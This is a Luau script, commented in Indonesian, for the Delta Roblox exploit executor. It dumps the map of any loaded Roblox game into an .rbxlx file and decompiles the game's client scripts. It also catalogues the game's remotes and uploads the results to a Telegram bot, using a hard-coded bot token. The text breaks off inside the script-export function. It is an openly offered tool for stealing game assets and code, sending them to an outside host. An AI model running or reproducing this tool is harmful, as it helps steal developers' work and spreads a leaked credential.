--[[
    ============================================================================
    BimSakSin Hub - UNIVERSAL ALL-GAMES Auto .RBXLX Dumper -> Telegram Bot
    Bot Target  : @BimSakSin_bot (Token Terpasang Siap Pakai)
    Target Game : SEMUA MAP ROBLOX (Universal PlaceId & Sub-Place Support)
    Platform    : Delta Executor (Android / iOS / PC) - Pure Luau Safe
    Workflow    :
      1. Langsung jalankan di Delta Execute (atau taruh di Delta/Autoexec).
      2. Otomatis mendeteksi Chat ID numerik Anda dari @BimSakSin_bot (cukup
         klik /start di @BimSakSin_bot jika belum pernah chat).
      3. Mengekspor seluruh map lengkap (.rbxlx) + 100% isi script & kegunaannya
         (_FullScripts.txt), lalu mengirimkannya langsung ke Telegram Anda.
    ============================================================================
]]

--// ============================================================================
--// KONFIGURASI TELEGRAM BOT (SUDAH DIISI - SIAP EXECUTE DI DELTA)
--// ============================================================================
local GEnv = (type(getgenv) == "function" and getgenv()) or _G

local TELEGRAM_CONFIG = {
    BotToken = tostring(GEnv.TELEGRAM_BOT_TOKEN or "9142965275:AAG3NmkYBHiI8WgY3p5PnFJbhEBT0x2MhoQ"),
    -- Catatan: @BimSakSin_bot adalah username bot. Script ini otomatis mengambil
    -- Chat ID numerik akun Anda saat Anda klik /start di @BimSakSin_bot!
    ChatId = tostring(GEnv.TELEGRAM_CHAT_ID or "@BimSakSin_bot"),

    SendRBXLX = true,                -- Kirim file .rbxlx map lengkap ke Telegram
    SendFullScripts = true,          -- Kirim juga file _FullScripts.txt (100% kode + kegunaan)
    MaxChunkBytes = 46 * 1024 * 1024 -- Batas aman 46 MB per file (limit Telegram Bot API = 50 MB)
}

--// 1. Tunggu Game & LocalPlayer Siap Sepenuhnya (Berlaku untuk Semua Map)
if not game:IsLoaded() then
    pcall(function()
        game.Loaded:Wait()
    end)
end

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local ReplicatedFirst = game:GetService("ReplicatedFirst")
local Lighting = game:GetService("Lighting")
local StarterGui = game:GetService("StarterGui")
local StarterPack = game:GetService("StarterPack")
local StarterPlayer = game:GetService("StarterPlayer")
local SoundService = game:GetService("SoundService")
local CollectionService = game:GetService("CollectionService")
local MarketplaceService = game:GetService("MarketplaceService")
local HttpService = game:GetService("HttpService")
local CoreGui = game:GetService("CoreGui")

local LocalPlayer = Players.LocalPlayer
if not LocalPlayer then
    Players:GetPropertyChangedSignal("LocalPlayer"):Wait()
    LocalPlayer = Players.LocalPlayer
end

--// 2. Universal Polyfills (Anti Nil-Call di Semua Versi Delta Android/iOS/PC)
local SafeWait = (type(task) == "table" and type(task.wait) == "function") and task.wait or wait

local function SafeSpawn(fn, ...)
    local args = { ... }
    if type(task) == "table" and type(task.spawn) == "function" then
        return task.spawn(function()
            fn(unpack(args))
        end)
    else
        local co = coroutine.create(function()
            fn(unpack(args))
        end)
        return coroutine.resume(co)
    end
end

local function SafeClear(tbl)
    if type(table.clear) == "function" then
        table.clear(tbl)
    else
        for k in pairs(tbl) do
            tbl[k] = nil
        end
    end
end

local function FromOffset(x, y)
    return UDim2.new(0, x, 0, y)
end

--// 3. Cegah Double-Run di Server (JobId) yang Sama Kecuali Diminta Ulang
local serverKey = tostring(game.PlaceId) .. "_" .. tostring(game.JobId)
if GEnv._BimSakSinUniversalDumperRan == serverKey and not GEnv.FORCE_REDUMP then
    return
end
GEnv._BimSakSinUniversalDumperRan = serverKey

--// 4. Tunggu Karakter Spawn (Dengan Timeout 8 Detik agar Map Menu/Lobby Tetap Jalan)
if not LocalPlayer.Character then
    local waitStart = os.clock()
    while not LocalPlayer.Character and (os.clock() - waitStart) < 8 do
        SafeWait(0.25)
    end
end
SafeWait(3.0)

--// 5. Deteksi Otomatis Nama Game & Buat Nama File Aman Lintas OS
local function SanitizeFileName(rawName)
    local clean = tostring(rawName or "")
    clean = string.gsub(clean, "[^%w%s%-_]", "")
    clean = string.gsub(clean, "%s+", "_")
    clean = string.gsub(clean, "_+", "_")
    clean = string.gsub(clean, "^_+", "")
    clean = string.gsub(clean, "_+$", "")
    if #clean == 0 then
        clean = "RobloxMap"
    end
    if #clean > 36 then
        clean = string.sub(clean, 1, 36)
    end
    return clean
end

local RAW_GAME_NAME = "Roblox Map"
pcall(function()
    local info = MarketplaceService:GetProductInfo(game.PlaceId)
    if type(info) == "table" and type(info.Name) == "string" and #info.Name > 0 then
        RAW_GAME_NAME = info.Name
    end
end)

local SAFE_GAME_SLUG = SanitizeFileName(RAW_GAME_NAME)
local BASE_NAME = string.format("%s_%s", SAFE_GAME_SLUG, tostring(game.PlaceId))
local RBXLX_FILE = BASE_NAME .. "_FullDetail.rbxlx"
local SCRIPTS_FILE = BASE_NAME .. "_FullScripts.txt"
local SPY_FILE = BASE_NAME .. "_LiveSpy.txt"
local CHATID_CACHE_FILE = "BimSakSin_TG_ChatId.txt"

--// 6. File I/O Helpers (Streaming Chunked Write untuk Hemat RAM Android/iOS)
local function SafeWrite(filename, content)
    if type(writefile) == "function" then
        local ok = pcall(writefile, filename, content)
        return ok
    end
    return false
end

local function SafeAppend(filename, content)
    if type(appendfile) == "function" then
        local ok = pcall(appendfile, filename, content)
        if ok then
            return true
        end
    end
    if type(readfile) == "function" and type(writefile) == "function" then
        local okR, prev = pcall(readfile, filename)
        local merged = (okR and type(prev) == "string" and prev or "") .. content
        return pcall(writefile, filename, merged)
    end
    return false
end

local function SafeRead(filename)
    if type(readfile) == "function" then
        local ok, data = pcall(readfile, filename)
        if ok and type(data) == "string" then
            return data
        end
    end
    return nil
end

local function FileExists(filename)
    if type(isfile) == "function" then
        local ok, res = pcall(isfile, filename)
        if ok and res == true then
            return true
        end
    end
    local data = SafeRead(filename)
    return (data ~= nil and #data > 100)
end

--// 7. Badge Status Mini Matte (BimSakSin Style - Zero Notification Spam)
local function GetSafeGuiParent()
    if type(gethui) == "function" then
        local okH, hui = pcall(gethui)
        if okH and typeof(hui) == "Instance" then
            return hui
        end
    end
    local okC, cg = pcall(function()
        local f = Instance.new("Folder")
        f.Parent = CoreGui
        f:Destroy()
        return CoreGui
    end)
    if okC and cg then
        return cg
    end
    return LocalPlayer:WaitForChild("PlayerGui")
end

local BADGE_NAME = "BimSakSin_UniversalTelegramDumper"
local GuiParent = GetSafeGuiParent()
local oldBadge = GuiParent:FindFirstChild(BADGE_NAME)
if oldBadge then
    oldBadge:Destroy()
end

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = BADGE_NAME
ScreenGui.ResetOnSpawn = false
ScreenGui.IgnoreGuiInset = true
ScreenGui.DisplayOrder = 1000
ScreenGui.Parent = GuiParent

local Badge = Instance.new("Frame")
Badge.Size = FromOffset(370, 62)
Badge.Position = UDim2.new(0.5, -185, 0, 12)
Badge.BackgroundColor3 = Color3.fromRGB(11, 12, 15)
Badge.BorderSizePixel = 0
Badge.Parent = ScreenGui
Instance.new("UICorner", Badge).CornerRadius = UDim.new(0, 10)

local Stroke = Instance.new("UIStroke")
Stroke.Thickness = 1.6
Stroke.Color = Color3.fromRGB(240, 240, 240)
Stroke.Parent = Badge

local Grad = Instance.new("UIGradient")
Grad.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0.0, Color3.fromRGB(255, 255, 255)),
    ColorSequenceKeypoint.new(0.5, Color3.fromRGB(30, 32, 38)),
    ColorSequenceKeypoint.new(1.0, Color3.fromRGB(255, 255, 255))
})
Grad.Parent = Stroke

SafeSpawn(function()
    local rot = 0
    while ScreenGui and ScreenGui.Parent do
        rot = (rot + 2) % 360
        Grad.Rotation = rot
        SafeWait(0.03)
    end
end)

local TitleLbl = Instance.new("TextLabel")
TitleLbl.Size = UDim2.new(1, -98, 0, 22)
TitleLbl.Position = FromOffset(10, 6)
TitleLbl.BackgroundTransparency = 1
TitleLbl.Text = "BIMSAKSIN -> @BimSakSin_bot: MULAI..."
TitleLbl.TextColor3 = Color3.fromRGB(245, 245, 245)
TitleLbl.Font = Enum.Font.GothamBlack
TitleLbl.TextSize = 11
TitleLbl.TextXAlignment = Enum.TextXAlignment.Left
TitleLbl.TextTruncate = Enum.TextTruncate.AtEnd
TitleLbl.Parent = Badge

local SubLbl = Instance.new("TextLabel")
SubLbl.Size = UDim2.new(1, -98, 0, 22)
SubLbl.Position = FromOffset(10, 30)
SubLbl.BackgroundTransparency = 1
SubLbl.Text = string.format("[%s] %s", tostring(game.PlaceId), RAW_GAME_NAME)
SubLbl.TextColor3 = Color3.fromRGB(185, 192, 204)
SubLbl.Font = Enum.Font.Code
SubLbl.TextSize = 10
SubLbl.TextXAlignment = Enum.TextXAlignment.Left
SubLbl.TextTruncate = Enum.TextTruncate.AtEnd
SubLbl.Parent = Badge

local RedumpBtn = Instance.new("TextButton")
RedumpBtn.Size = FromOffset(28, 26)
RedumpBtn.Position = UDim2.new(1, -90, 0.5, -13)
RedumpBtn.BackgroundColor3 = Color3.fromRGB(42, 46, 56)
RedumpBtn.Text = "RE"
RedumpBtn.TextColor3 = Color3.fromRGB(245, 245, 245)
RedumpBtn.Font = Enum.Font.GothamBlack
RedumpBtn.TextSize = 10
RedumpBtn.Parent = Badge
Instance.new("UICorner", RedumpBtn).CornerRadius = UDim.new(0, 6)

local ResendBtn = Instance.new("TextButton")
ResendBtn.Size = FromOffset(28, 26)
ResendBtn.Position = UDim2.new(1, -59, 0.5, -13)
ResendBtn.BackgroundColor3 = Color3.fromRGB(24, 118, 185)
ResendBtn.Text = "TG"
ResendBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
ResendBtn.Font = Enum.Font.GothamBlack
ResendBtn.TextSize = 10
ResendBtn.Parent = Badge
Instance.new("UICorner", ResendBtn).CornerRadius = UDim.new(0, 6)

local CloseBtn = Instance.new("TextButton")
CloseBtn.Size = FromOffset(24, 26)
CloseBtn.Position = UDim2.new(1, -28, 0.5, -13)
CloseBtn.BackgroundColor3 = Color3.fromRGB(34, 36, 44)
CloseBtn.Text = "X"
CloseBtn.TextColor3 = Color3.fromRGB(245, 245, 245)
CloseBtn.Font = Enum.Font.GothamBlack
CloseBtn.TextSize = 11
CloseBtn.Parent = Badge
Instance.new("UICorner", CloseBtn).CornerRadius = UDim.new(0, 6)

CloseBtn.MouseButton1Click:Connect(function()
    ScreenGui:Destroy()
end)

local function SetStatus(titleTxt, subTxt)
    if ScreenGui and ScreenGui.Parent then
        TitleLbl.Text = titleTxt
        SubLbl.Text = subTxt
    end
end

--// 8. Telegram Bot API Client + Auto-Resolve Numeric Chat ID dari @BimSakSin_bot
local function GetHttpRequestFunc()
    if type(request) == "function" then
        return request
    end
    if type(http_request) == "function" then
        return http_request
    end
    if type(syn) == "table" and type(syn.request) == "function" then
        return syn.request
    end
    if type(fluxus) == "table" and type(fluxus.request) == "function" then
        return fluxus.request
    end
    if type(http) == "table" and type(http.request) == "function" then
        return http.request
    end
    return nil
end

local function IsNumericChatId(val)
    local s = tostring(val or "")
    s = string.gsub(s, "%s+", "")
    return (string.match(s, "^%-?%d+$") ~= nil)
end

local function ResolveNumericChatId()
    -- 1. Cek jika ChatId di konfigurasi sudah berupa angka (misal 123456789)
    local cfgId = string.gsub(tostring(TELEGRAM_CONFIG.ChatId or ""), "%s+", "")
    if IsNumericChatId(cfgId) then
        return cfgId
    end

    -- 2. Cek cache lokal di Delta/Workspace/BimSakSin_TG_ChatId.txt
    local cached = SafeRead(CHATID_CACHE_FILE)
    if cached then
        local cleanCached = string.gsub(cached, "%s+", "")
        if IsNumericChatId(cleanCached) then
            TELEGRAM_CONFIG.ChatId = cleanCached
            return cleanCached
        end
    end

    -- 3. Auto-ambil Chat ID numerik Anda dari riwayat /start ke @BimSakSin_bot via getUpdates
    local reqFn = GetHttpRequestFunc()
    if not reqFn then
        return nil
    end

    local url = string.format("https://api.telegram.org/bot%s/getUpdates?limit=25", TELEGRAM_CONFIG.BotToken)
    local okReq, res = pcall(function()
        return reqFn({
            Url = url,
            Method = "GET"
        })
    end)

    if not okReq or type(res) ~= "table" then
        return nil
    end

    local body = tostring(res.Body or res.body or "")
    local foundId = nil

    pcall(function()
        local decoded = HttpService:JSONDecode(body)
        if type(decoded) == "table" and decoded.ok == true and type(decoded.result) == "table" then
            for i = #decoded.result, 1, -1 do
                local upd = decoded.result[i]
                if type(upd) == "table" then
                    local msg = upd.message or upd.edited_message or upd.channel_post or upd.my_chat_member
                    if type(msg) == "table" and type(msg.chat) == "table" and msg.chat.id ~= nil then
                        local candidate = tostring(msg.chat.id)
                        if IsNumericChatId(candidate) then
                            foundId = candidate
                            break
                        end
                    end
                end
            end
        end
    end)

    if not foundId then
        for idMatch in string.gmatch(body, '"chat"%s*:%s*{[^}]*"id"%s*:%s*(%-?%d+)') do
            foundId = idMatch
        end
    end

    if foundId and IsNumericChatId(foundId) then
        TELEGRAM_CONFIG.ChatId = foundId
        SafeWrite(CHATID_CACHE_FILE, foundId)
        return foundId
    end

    return nil
end

local function TelegramSendDocument(targetChatId, fileName, fileBytes, captionText)
    local reqFn = GetHttpRequestFunc()
    if not reqFn then
        return false, "Executor tidak mendukung HTTP request()"
    end

    local url = string.format("https://api.telegram.org/bot%s/sendDocument", TELEGRAM_CONFIG.BotToken)
    local boundary = "----BimSakSinBoundary" .. tostring(os.time()) .. tostring(math.random(100000, 999999))
    local CRLF = "\r\n"

    local bodyParts = {
        "--" .. boundary .. CRLF,
        'Content-Disposition: form-data; name="chat_id"' .. CRLF .. CRLF,
        tostring(targetChatId) .. CRLF,

        "--" .. boundary .. CRLF,
        'Content-Disposition: form-data; name="caption"' .. CRLF .. CRLF,
        tostring(captionText or "") .. CRLF,

        "--" .. boundary .. CRLF,
        string.format('Content-Disposition: form-data; name="document"; filename="%s"%s', tostring(fileName), CRLF),
        "Content-Type: application/octet-stream" .. CRLF .. CRLF,
        fileBytes,
        CRLF .. "--" .. boundary .. "--" .. CRLF
    }

    local payload = table.concat(bodyParts)

    local okReq, res = pcall(function()
        return reqFn({
            Url = url,
            Method = "POST",
            Headers = {
                ["Content-Type"] = "multipart/form-data; boundary=" .. boundary
            },
            Body = payload
        })
    end)

    if not okReq or type(res) ~= "table" then
        return false, "Gagal koneksi HTTP ke api.telegram.org"
    end

    local statusCode = tonumber(res.StatusCode or res.status_code or 0) or 0
    local respBody = tostring(res.Body or res.body or "")

    if statusCode >= 200 and statusCode < 300 and string.find(respBody, '"ok":true', 1, true) then
        return true, "Terkirim (" .. tostring(math.floor(#fileBytes / 1024)) .. " KB)"
    end

    local errDesc = "HTTP " .. tostring(statusCode)
    pcall(function()
        local decoded = HttpService:JSONDecode(respBody)
        if type(decoded) == "table" and decoded.description then
            errDesc = errDesc .. ": " .. tostring(decoded.description)
        end
    end)
    return false, errDesc
end

local function SendFileToTelegramAutoChunked(targetChatId, fileName, fileBytes, baseCaption)
    local totalBytes = #fileBytes
    local maxChunk = TELEGRAM_CONFIG.MaxChunkBytes

    if totalBytes <= maxChunk then
        return TelegramSendDocument(targetChatId, fileName, fileBytes, baseCaption)
    end

    local totalParts = math.ceil(totalBytes / maxChunk)
    local allOk = true
    local lastMsg = ""

    for partIdx = 1, totalParts do
        local startPos = ((partIdx - 1) * maxChunk) + 1
        local endPos = math.min(partIdx * maxChunk, totalBytes)
        local slice = string.sub(fileBytes, startPos, endPos)
        local partName = string.format("%s.part%dof%d.rbxlx", BASE_NAME, partIdx, totalParts)
        local partCaption = string.format("%s\n[Bagian %d/%d - %d KB]", baseCaption, partIdx, totalParts, math.floor(#slice / 1024))

        SetStatus(
            string.format("3/3 KIRIM TELEGRAM (%d/%d)...", partIdx, totalParts),
            partName
        )

        local okPart, msgPart = TelegramSendDocument(targetChatId, partName, slice, partCaption)
        lastMsg = msgPart
        if not okPart then
            allOk = false
            break
        end
        SafeWait(1.0)
    end

    return allOk, lastMsg
end

--// 9. Built-in Pure Luau .RBXLX XML Serializer (Universal Semua Map Roblox)
local function XmlEscape(str)
    local s = tostring(str)
    s = string.gsub(s, "&", "&amp;")
    s = string.gsub(s, "<", "&lt;")
    s = string.gsub(s, ">", "&gt;")
    s = string.gsub(s, '"', "&quot;")
    s = string.gsub(s, "'", "&apos;")
    s = string.gsub(s, "[%z\1-\8\11\12\14-\31]", "")
    return s
end

local LB = string.char(91)
local RB = string.char(93)
local CDATA_OPEN = "<!" .. LB .. "CDATA" .. LB
local CDATA_CLOSE = RB .. RB .. ">"
local CDATA_END_PAT = RB .. RB .. ">"
local CDATA_END_REP = RB .. RB .. "><![CDATA" .. LB .. ">"

local function WrapCData(str)
    local s = tostring(str)
    s = string.gsub(s, "[%z\1-\8\11\12\14-\31]", "")
    s = string.gsub(s, CDATA_END_PAT, CDATA_END_REP)
    return CDATA_OPEN .. s .. CDATA_CLOSE
end

local ReferentCounter = 0
local function NextReferent()
    ReferentCounter = ReferentCounter + 1
    return "RBX" .. tostring(ReferentCounter)
end

local canDecompile = (type(decompile) == "function")
local DecompileCache = {}

local function GetScriptSource(inst)
    if DecompileCache[inst] ~= nil then
        return DecompileCache[inst]
    end
    local sourceText = ""
    if canDecompile then
        local ok, res = pcall(decompile, inst)
        if ok and type(res) == "string" and #res > 0 then
            sourceText = res
        else
            sourceText = "-- [Decompile gagal atau bytecode kosong untuk: " .. inst:GetFullName() .. "]"
        end
    else
        sourceText = "-- [Executor tidak menyediakan fungsi decompile() untuk: " .. inst:GetFullName() .. "]"
    end
    DecompileCache[inst] = sourceText
    return sourceText
end

local function SerializeInstanceProperties(inst, buf)
    table.insert(buf, '<Properties>')
    table.insert(buf, '<string name="Name">' .. XmlEscape(inst.Name) .. '</string>')

    if type(inst.GetAttributes) == "function" then
        local okA, attrs = pcall(function()
            return inst:GetAttributes()
        end)
        if okA and type(attrs) == "table" then
            local attrList = {}
            for k, v in pairs(attrs) do
                table.insert(attrList, tostring(k) .. "=" .. tostring(v))
            end
            if #attrList > 0 then
                table.insert(buf, '<!-- Attributes: ' .. XmlEscape(table.concat(attrList, "; ")) .. ' -->')
            end
        end
    end

    pcall(function()
        local tags = CollectionService:GetTags(inst)
        if tags and #tags > 0 then
            table.insert(buf, '<!-- Tags: ' .. XmlEscape(table.concat(tags, ", ")) .. ' -->')
        end
    end)

    if inst:IsA("LuaSourceContainer") then
        local src = GetScriptSource(inst)
        table.insert(buf, '<ProtectedString name="Source">' .. WrapCData(src) .. '</ProtectedString>')
        if inst:IsA("BaseScript") then
            pcall(function()
                table.insert(buf, '<bool name="Disabled">' .. tostring(inst.Disabled) .. '</bool>')
            end)
        end
    end

    if inst:IsA("BasePart") then
        pcall(function()
            local cf = inst.CFrame
            local x, y, z, r00, r01, r02, r10, r11, r12, r20, r21, r22 = cf:GetComponents()
            table.insert(buf, string.format(
                '<CoordinateFrame name="CFrame"><X>%.6f</X><Y>%.6f</Y><Z>%.6f</Z><R00>%.6f</R00><R01>%.6f</R01><R02>%.6f</R02><R10>%.6f</R10><R11>%.6f</R11><R12>%.6f</R12><R20>%.6f</R20><R21>%.6f</R21><R22>%.6f</R22></CoordinateFrame>',
                x, y, z, r00, r01, r02, r10, r11, r12, r20, r21, r22
            ))
        end)
        pcall(function()
            local sz = inst.Size
            table.insert(buf, string.format('<Vector3 name="size"><X>%.6f</X><Y>%.6f</Y><Z>%.6f</Z></Vector3>', sz.X, sz.Y, sz.Z))
        end)
        pcall(function()
            local c = inst.Color
            table.insert(buf, string.format('<Color3 name="Color3uint8"><R>%.4f</R><G>%.4f</G><B>%.4f</B></Color3>', c.R, c.G, c.B))
        end)
        pcall(function()
            table.insert(buf, string.format('<float name="Transparency">%.4f</float>', inst.Transparency))
            table.insert(buf, '<bool name="Anchored">' .. tostring(inst.Anchored) .. '</bool>')
            table.insert(buf, '<bool name="CanCollide">' .. tostring(inst.CanCollide) .. '</bool>')
            table.insert(buf, '<token name="Material">' .. tostring(inst.Material.Value) .. '</token>')
        end)
        if inst:IsA("Part") then
            pcall(function()
                table.insert(buf, '<token name="shape">' .. tostring(inst.Shape.Value) .. '</token>')
            end)
        elseif inst:IsA("MeshPart") then
            pcall(function()
                table.insert(buf, '<Content name="MeshId"><url>' .. XmlEscape(inst.MeshId) .. '</url></Content>')
                table.insert(buf, '<Content name="TextureID"><url>' .. XmlEscape(inst.TextureID) .. '</url></Content>')
            end)
        end
    end

    if inst:IsA("Model") then
        pcall(function()
            local cf = inst:GetPivot()
            local x, y, z, r00, r01, r02, r10, r11, r12, r20, r21, r22 = cf:GetComponents()
            table.insert(buf, string.format(
                '<OptionalCoordinateFrame name="WorldPivotData"><CFrame><X>%.6f</X><Y>%.6f</Y><Z>%.6f</Z><R00>%.6f</R00><R01>%.6f</R01><R02>%.6f</R02><R10>%.6f</R10><R11>%.6f</R11><R12>%.6f</R12><R20>%.6f</R20><R21>%.6f</R21><R22>%.6f</R22></CFrame></OptionalCoordinateFrame>',
                x, y, z, r00, r01, r02, r10, r11, r12, r20, r21, r22
            ))
        end)
    end

    if inst:IsA("ProximityPrompt") then
        pcall(function()
            table.insert(buf, '<string name="ActionText">' .. XmlEscape(inst.ActionText) .. '</string>')
            table.insert(buf, '<string name="ObjectText">' .. XmlEscape(inst.ObjectText) .. '</string>')
            table.insert(buf, string.format('<float name="HoldDuration">%.4f</float>', inst.HoldDuration))
            table.insert(buf, string.format('<float name="MaxActivationDistance">%.4f</float>', inst.MaxActivationDistance))
            table.insert(buf, '<bool name="Enabled">' .. tostring(inst.Enabled) .. '</bool>')
        end)
    end

    if inst:IsA("ClickDetector") then
        pcall(function()
            table.insert(buf, string.format('<float name="MaxActivationDistance">%.4f</float>', inst.MaxActivationDistance))
        end)
    end

    if inst:IsA("StringValue") then
        pcall(function()
            table.insert(buf, '<string name="Value">' .. XmlEscape(inst.Value) .. '</string>')
        end)
    elseif inst:IsA("NumberValue") then
        pcall(function()
            table.insert(buf, '<double name="Value">' .. tostring(inst.Value) .. '</double>')
        end)
    elseif inst:IsA("IntValue") then
        pcall(function()
            table.insert(buf, '<int64 name="Value">' .. tostring(inst.Value) .. '</int64>')
        end)
    elseif inst:IsA("BoolValue") then
        pcall(function()
            table.insert(buf, '<bool name="Value">' .. tostring(inst.Value) .. '</bool>')
        end)
    elseif inst:IsA("Vector3Value") then
        pcall(function()
            local v = inst.Value
            table.insert(buf, string.format('<Vector3 name="Value"><X>%.6f</X><Y>%.6f</Y><Z>%.6f</Z></Vector3>', v.X, v.Y, v.Z))
        end)
    elseif inst:IsA("CFrameValue") then
        pcall(function()
            local cf = inst.Value
            local x, y, z, r00, r01, r02, r10, r11, r12, r20, r21, r22 = cf:GetComponents()
            table.insert(buf, string.format(
                '<CoordinateFrame name="Value"><X>%.6f</X><Y>%.6f</Y><Z>%.6f</Z><R00>%.6f</R00><R01>%.6f</R01><R02>%.6f</R02><R10>%.6f</R10><R11>%.6f</R11><R12>%.6f</R12><R20>%.6f</R20><R21>%.6f</R21><R22>%.6f</R22></CoordinateFrame>',
                x, y, z, r00, r01, r02, r10, r11, r12, r20, r21, r22
            ))
        end)
    end

    if inst:IsA("TextLabel") or inst:IsA("TextButton") or inst:IsA("TextBox") then
        pcall(function()
            table.insert(buf, '<string name="Text">' .. XmlEscape(inst.Text) .. '</string>')
        end)
    end

    if inst:IsA("Sound") then
        pcall(function()
            table.insert(buf, '<Content name="SoundId"><url>' .. XmlEscape(inst.SoundId) .. '</url></Content>')
        end)
    elseif inst:IsA("Animation") then
        pcall(function()
            table.insert(buf, '<Content name="AnimationId"><url>' .. XmlEscape(inst.AnimationId) .. '</url></Content>')
        end)
    end

    table.insert(buf, '</Properties>')
end

local function ExportCustomRBXLX()
    ReferentCounter = 0
    local header = table.concat({
        '<roblox xmlns:xmime="http://www.w3.org/2005/05/xmlmime" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:noNamespaceSchemaLocation="http://www.roblox.com/roblox.xsd" version="4">',
        '<External>null</External>',
        '<External>nil</External>'
    }, "\n") .. "\n"

    if not SafeWrite(RBXLX_FILE, header) then
        return false, 0
    end

    local chunkBuf = {}
    local itemCount = 0

    local function FlushChunk()
        if #chunkBuf > 0 then
            SafeAppend(RBXLX_FILE, table.concat(chunkBuf, "\n") .. "\n")
            SafeClear(chunkBuf)
        end
    end

    local function WriteNode(inst)
        if inst.Parent == workspace and Players:GetPlayerFromCharacter(inst) then
            return
        end

        itemCount = itemCount + 1
        local cls = XmlEscape(inst.ClassName)
        local ref = NextReferent()
        table.insert(chunkBuf, string.format('<Item class="%s" referent="%s">', cls, ref))
        SerializeInstanceProperties(inst, chunkBuf)

        if #chunkBuf >= 400 then
            FlushChunk()
        end
        if itemCount % 600 == 0 then
            SetStatus("1/3 MEMBANGUN .RBXLX...", "Tersimpan: " .. tostring(itemCount) .. " objek (" .. SAFE_GAME_SLUG .. ")")
            SafeWait()
        end

        local okC, children = pcall(function()
            return inst:GetChildren()
        end)
        if okC and type(children) == "table" then
            for i = 1, #children do
                WriteNode(children[i])
            end
        end

        table.insert(chunkBuf, '</Item>')
    end

    local servicesToExport = {
        workspace,
        Lighting,
        ReplicatedFirst,
        ReplicatedStorage,
        StarterGui,
        StarterPack,
        StarterPlayer,
        SoundService
    }

    for _, svc in ipairs(servicesToExport) do
        if svc then
            WriteNode(svc)
        end
    end

    local ps = LocalPlayer:FindFirstChildOfClass("PlayerScripts")
    local pg = LocalPlayer:FindFirstChildOfClass("PlayerGui")
    if ps or pg then
        table.insert(chunkBuf, '<Item class="Folder" referent="' .. NextReferent() .. '">')
        table.insert(chunkBuf, '<Properties><string name="Name">_CapturedClientRuntime</string></Properties>')
        if ps then WriteNode(ps) end
        if pg then WriteNode(pg) end
        table.insert(chunkBuf, '</Item>')
    end

    table.insert(chunkBuf, '</roblox>')
    FlushChunk()
    return true, itemCount
end

--// 10. Universal Script Classifier (Cocok untuk Semua Genre Game Roblox)
local function DetectScriptPurpose(name, source)
    local combined = string.lower(name .. "\n" .. string.sub(source, 1, 4000))
    local tags = {}
    local checks = {
        { "Movement / Speed / Training", { "walkspeed", "jumppower", "treadmill", "sprint", "dash", "fly", "speed", "stamina" } },
        { "Pet / Mount / Creature / Catch", { "pet", "horse", "mount", "catch", "lasso", "tame", "hatch", "egg", "animal" } },
        { "Plot / Tycoon / Base / Lock", { "plot", "tycoon", "base", "stall", "pen", "ranch", "lock", "owner", "claim" } },
        { "Combat / Weapon / Hitbox / Damage", { "weapon", "gun", "sword", "damage", "hitbox", "attack", "combat", "health" } },
        { "Teleport / Zone / World / Portal", { "teleport", "zone", "biome", "portal", "world", "stage", "checkpoint" } },
        { "Economy / Shop / Currency / Gacha", { "shop", "sell", "buy", "cash", "coin", "gem", "money", "upgrade", "rebirth", "trade" } },
        { "Inventory / Data / Profile", { "inventory", "backpack", "equip", "datastore", "profile", "save", "stat" } },
        { "Anti-Cheat / Security / Kick", { "anticheat", "anti", "kick", "ban", "exploit", "detect", "verify" } },
        { "Network / Remote Handler", { "fireserver", "invokeserver", "onclientevent", "remote" } },
        { "UI / HUD Controller", { "screengui", "mousebutton1click", "tweenservice", "hud", "menu" } }
    }
    for _, item in ipairs(checks) do
        local label = item[1]
        local kws = item[2]
        for _, kw in ipairs(kws) do
            if string.find(combined, kw, 1, true) then
                table.insert(tags, label)
                break
            end
        end
    end
    if #tags == 0 then
        return "Utility / General Map Logic"
    end
    return table.concat(tags, " | ")
end

local function ExportAllUncutScripts(rbxlxMethod)
    local headerLines = {
        "================================================================================",
        "BIMSAKSIN HUB - UNIVERSAL 100% UNCUT SCRIPTS & MAP ARCHITECTURE REPORT",
        string.format("Game Name : %s", RAW_GAME_NAME),
        string.format("PlaceId   : %s | GameId (Universe): %s", tostring(game.PlaceId), tostring(game.GameId)),
        string.format("RBXLX File: %s (%s)", RBXLX_FILE, rbxlxMethod),
        "================================================================================\n",
        "=== [BAGIAN A] DAFTAR SEMUA REMOTES & BINDABLES ==="
    }

    local remoteRoots = {
        ReplicatedStorage,
        workspace,
        LocalPlayer:FindFirstChildOfClass("PlayerGui"),
        LocalPlayer:FindFirstChildOfClass("PlayerScripts"),
        LocalPlayer:FindFirstChildOfClass("Backpack")
    }
    local remoteCount = 0
    for _, root in ipairs(remoteRoots) do
        if root then
            for _, inst in ipairs(root:GetDescendants()) do
                if inst:IsA("RemoteEvent") or inst:IsA("RemoteFunction") or inst:IsA("UnreliableRemoteEvent") or inst:IsA("BindableEvent") or inst:IsA("BindableFunction") then
                    remoteCount = remoteCount + 1
                    local okF, fn = pcall(function() return inst:GetFullName() end)
                    table.insert(headerLines, string.format("[%s] %s", inst.ClassName, okF and fn or inst.Name))
                end
            end
        end
    end

    table.insert(headerLines, "\n=== [BAGIAN B] SEMUA SCRIPT & KEGUNAANNYA (100% FULL CODE TANPA POTONG) ===\n")
    SafeWrite(SCRIPTS_FILE, table.concat(headerLines, "\n"))

    local scriptContainers = {
        ReplicatedFirst,
        ReplicatedStorage,
        workspace,
        StarterGui,
        StarterPack,
        StarterPlayer,
        LocalPlayer:FindFirstChildOfClass("PlayerScripts"),
        LocalPlayer:FindFirstChildOfClass("PlayerGui"),
        LocalPlayer.Character
    }

    local seenScripts = {}
    local totalScripts = 0

    for _, root in ipairs(scriptContainers) do
        if root then
            for _, inst in ipairs(root:GetDescendants()) do
                if (inst:IsA("LocalScript") or inst:IsA("ModuleScript") or inst:IsA("Script")) and not seenScripts[inst] then
                    seenScripts[inst] = true
                    totalScripts = totalScripts + 1

                    local okF, fullPath = pcall(function() return inst:GetFullName() end)
                    local pathStr = okF and fullPath or inst.Name
                    local src = GetScriptSource(inst)
                    local purpose = DetectScriptPurpose(inst.Name, src)

                    local block = table.concat({
                        "--------------------------------------------------------------------------------",
                        string.format("SCRIPT #%d : [%s] %s", totalScripts, inst.ClassName, pathStr),
                        string.format("KEGUNAAN  : %s", purpose),
                        string.format("PANJANG   : %d karakter", #src),
